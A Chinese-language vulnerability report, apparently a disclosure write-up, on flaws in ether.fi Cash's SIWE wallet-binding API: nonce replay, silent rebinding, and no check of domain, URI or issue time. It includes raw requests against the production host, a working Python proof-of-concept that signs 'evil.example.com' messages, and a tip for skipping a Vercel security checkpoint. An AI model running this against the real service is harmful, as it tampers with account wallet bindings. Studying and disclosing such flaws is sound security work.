# ether.fi cash-api SIWE 绑定接口校验缺陷（nonce 重放 + domain/uri/issuedAt 未校验）

入口：`POST https://production.cash-api.aws.ether.fi/api/v2/auth/siwe/verify`
配套：`GET /api/v2/auth/siwe/nonce`、`GET /api/v2/auth/siwe/connected-address`
组件：ether.fi Cash cash-api（NestJS），SIWE / EIP-4361 消息 + EIP-191 personal_sign
严重度：low（需已登录会话；不签发会话票据；nonce 按会话绑定；签名校验有效）

## 前置条件

1. 一个已登录的生产会话：
   - `Cookie: session_<uid>=<token>`
   - `X-Active-User: <uid>`
   - `X-Client-Platform: web`
   - `Origin: https://www.ether.fi`
2. 本地可控 EOA 私钥（`eth_account` 现场生成即可，零资产，仅用于 EIP-191 personal_sign）。
3. nonce 必须取自**同一会话**（跨会话会 400 Nonce mismatch）。
4. 消息模板可与前端 chunk（`/app/cash/.../chunks/*.js` 的 EIP-4361 拼装逻辑）对齐；实测格式：

```
<domain> wants you to sign in with your Ethereum account:
<0xAddress>

I verify my ownership of this address for ether.fi

URI: https://www.ether.fi
Version: 1
Chain ID: 1
Nonce: <session nonce>
Issued At: <ISO8601>
```

## 缺陷 1：nonce 使用后不消费，签名可重放

```
POST /api/v2/auth/siwe/verify HTTP/2
Host: production.cash-api.aws.ether.fi
Content-Type: application/json
Cookie: session_<uid>=<token>
X-Active-User: <uid>
X-Client-Platform: web
Origin: https://www.ether.fi

{"message":"<EIP-4361 文本>","signature":"0x<65B>"}
```

- 首次：`201`，空体，**无 Set-Cookie**（即不换发会话，排除「SIWE 换会话」假设）；
  `GET /api/v2/auth/siwe/connected-address` → `200 {"address":"0x..."}`。
- 同一条 message+signature **原样重放** → 仍 `201`。说明 nonce 未被服务端消费/轮换。

## 缺陷 2：同一 nonce 可反复改绑，绑定被静默覆盖

保持同一 nonce，换一个本地 EOA 重新签名后再次 POST verify：

- 返回 `201`；
- `connected-address` 变为新地址，无任何确认步骤（last-write-wins）。

即：拿到一条曾成功使用过的会话 nonce，可无限次把该会话的钱包绑定指到任意自控地址。

## 缺陷 3：不校验 domain / uri / issuedAt

同一 nonce，把消息改成：

- `domain = evil.example.com`
- `URI: https://evil.example.com`
- `Issued At: 2025-01-01T00:00:00.000Z`（一年前）

→ 仍 `201`。说明服务端未按 EIP-4361 校验 domain/uri 绑定，也没有 issuedAt/expiration 时间窗。

## 阴性对照（限定影响面，必做）

| 对照 | 结果 |
|---|---|
| 匿名 `GET /api/v2/auth/siwe/nonce` / 匿名 `POST .../verify` | `401 {"message":"Session required"}` |
| 会话 A 的 nonce 拿到会话 B 提交 | `400 Nonce mismatch` |
| message 的 address 与签名恢复地址不一致 | `400 "Signature verification failed"` |
| 65 字节全零签名 | 同上 `400` |
| verify 成功后的响应 | 201 空体、**无 Set-Cookie**（不签发会话） |
| `POST /api/v2/sessions/verify` | 匿名 401；普通会话 403 error 1256（功能门），不换发会话 |

结论：签名校验与 nonce-会话绑定本身有效，无跨会话/伪造签名绕过；缺陷在于 nonce 不一次性消费与 SIWE 域/时效字段未校验，因此只影响「已持有会话时钱包绑定被重复接受/覆写」。

## 复现脚本（python3 + eth_account + requests）

```python
import json, time, requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE = "https://production.cash-api.aws.ether.fi"
UID  = "<uid>"
COOKIE = f"session_{UID}=<token>"
WALLET_FILE = "wallet.json"   # {"address": "...", "key": "0x..."}，本地生成

S = requests.Session()
S.trust_env = False  # 直连，绕开本机代理
H = {
    "Cookie": COOKIE,
    "X-Active-User": UID,
    "X-Client-Platform": "web",
    "Origin": "https://www.ether.fi",
    "Content-Type": "application/json",
}

def get_nonce():
    r = S.get(f"{BASE}/api/v2/auth/siwe/nonce", headers=H, timeout=20)
    print("nonce", r.status_code, r.text[:200])
    return r.json()["nonce"]

def build_msg(addr, nonce, domain="www.ether.fi", uri="https://www.ether.fi",
              issued_at=None):
    issued_at = issued_at or time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())
    return (f"{domain} wants you to sign in with your Ethereum account:\n"
            f"{addr}\n\n"
            f"I verify my ownership of this address for ether.fi\n\n"
            f"URI: {uri}\nVersion: 1\nChain ID: 1\nNonce: {nonce}\nIssued At: {issued_at}")

def sign(key, msg):
    return Account.sign_message(encode_defunct(text=msg), private_key=key).signature.hex()

def verify(msg, sig):
    r = S.post(f"{BASE}/api/v2/auth/siwe/verify", headers=H,
               data=json.dumps({"message": msg, "signature": sig}), timeout=30)
    print("verify", r.status_code, "len", len(r.content),
          "set-cookie:", r.headers.get("set-cookie"))
    return r

def connected():
    r = S.get(f"{BASE}/api/v2/auth/siwe/connected-address", headers=H, timeout=20)
    print("connected-address", r.status_code, r.text[:200])
    return r

w1 = json.load(open(WALLET_FILE))
w2 = {"address": Account.create().address, "key": None}
acct2 = Account.create()

nonce = get_nonce()
msg1 = build_msg(w1["address"], nonce)
sig1 = sign(w1["key"], msg1)
verify(msg1, sig1)          # 期望 201
connected()

verify(msg1, sig1)          # 重放：仍 201 = nonce 未消费
msg2 = build_msg(acct2.address, nonce)
verify(msg2, sign(acct2.key, msg2))   # 201，connected-address 变新地址
connected()

msg3 = build_msg(w1["address"], nonce, "evil.example.com",
                 "https://evil.example.com", "2025-01-01T00:00:00.000Z")
verify(msg3, sign(w1["key"], msg3))   # 201 = domain/uri/issuedAt 未校验
```

## 判据汇总

- 同一条 message+signature 第二次 verify 仍 201 → nonce 不消费。
- 同一 nonce + 不同地址的新签名仍 201，且 connected-address 变化 → 绑定可覆写。
- domain/uri 换 evil、issuedAt 回退一年仍 201 → 未校验 SIWE 域与时间窗。
- 必须有阴性对照（匿名 401 / 跨会话 400 nonce mismatch / 签名不符 400），否则不能排除「正常绑定」。

## 失败时的常见原因

- 直接 curl 走本机代理 → 拿到代理页/TLS 重置；用 `--noproxy '*'` 或 `requests.trust_env=False`。
- 访问 `www.ether.fi/app/cash` 会撞 Vercel Security Checkpoint；直连 `production.cash-api.aws.ether.fi` 可跳过。
- nonce 取自别的会话 → 400 Nonce mismatch。
- 消息文本与前端模板不一致（换行、文案、字段顺序）会被判签名不符或解析失败；用抓到的真实模板逐字节对齐。
- 会话本身就是匿名/过期 → 401 Session required。